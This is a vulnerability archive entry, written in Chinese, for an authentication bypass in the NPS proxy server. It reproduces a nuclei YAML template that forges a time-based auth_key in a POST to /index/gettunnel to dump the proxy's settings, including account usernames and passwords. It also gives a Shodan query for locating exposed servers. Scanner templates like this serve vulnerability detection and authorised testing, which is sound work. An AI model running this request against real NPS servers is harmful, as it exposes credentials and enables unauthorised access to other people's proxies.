---
title: 'nps-auth-bypass: NPS - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: nps
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nps/nps-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/QLHI9YPZDBNah14_7j1_J25wiLn9UfSZpfUuuQric7sgoLOYI-tw0DsyoptGqG927jE6R3bQg4NJFWYe8f2z
references:
- https://github.com/0xf4n9x/NPS-AUTH-BYPASS
- https://github.com/Phuong39/nps-auth-bypass
- https://github.com/canc3s/NpsBypass
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/nps/nps-auth-bypass.yaml
- https://cve.imfht.com/detail/CVE-2022-40494
---

# nps-auth-bypass: NPS - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QLHI9YPZDBNah14_7j1_J25wiLn9UfSZpfUuuQric7sgoLOYI-tw0DsyoptGqG927jE6R3bQg4NJFWYe8f2z) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nps
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This will reveal all parameters configured on the NPS, including the account username and password of the proxy.

## PoC

```yaml
id: nps-auth-bypass

info:
  name: NPS - Authentication Bypass
  author: SleepingBag945
  severity: high
  description: |
    This will reveal all parameters configured on the NPS, including the account username and password of the proxy.
  reference:
    - https://mari0er.club/post/nps.html/
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"window.nps"
  tags: nps,auth-bypass,vuln

http:
  - raw:
      - |
        POST /index/gettunnel HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        auth_key={{md5(unix_time())}}&timestamp={{unix_time()}}&offset=0&limit=10&type=socks5&client_id=&search=

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"VerifyKey":'
          - 'Password":'
          - 'Id":'
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a0308b05fb9da755f6f66571306df099a3a1b32735a5bbf5df50f34f6a1e827e022100c9c92236479f69ee1a49b3ba4bc873a7b181066fd6b8d99c0fb173c8eb28e544:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nps-auth-bypass-nps-authentication-bypass.yaml`](../../pocs/2025/2025_nps-auth-bypass-nps-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nps/nps-auth-bypass.yaml
- https://github.com/0xf4n9x/NPS-AUTH-BYPASS
- https://github.com/Phuong39/nps-auth-bypass
- https://github.com/canc3s/NpsBypass
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/nps/nps-auth-bypass.yaml
- https://cve.imfht.com/detail/CVE-2022-40494
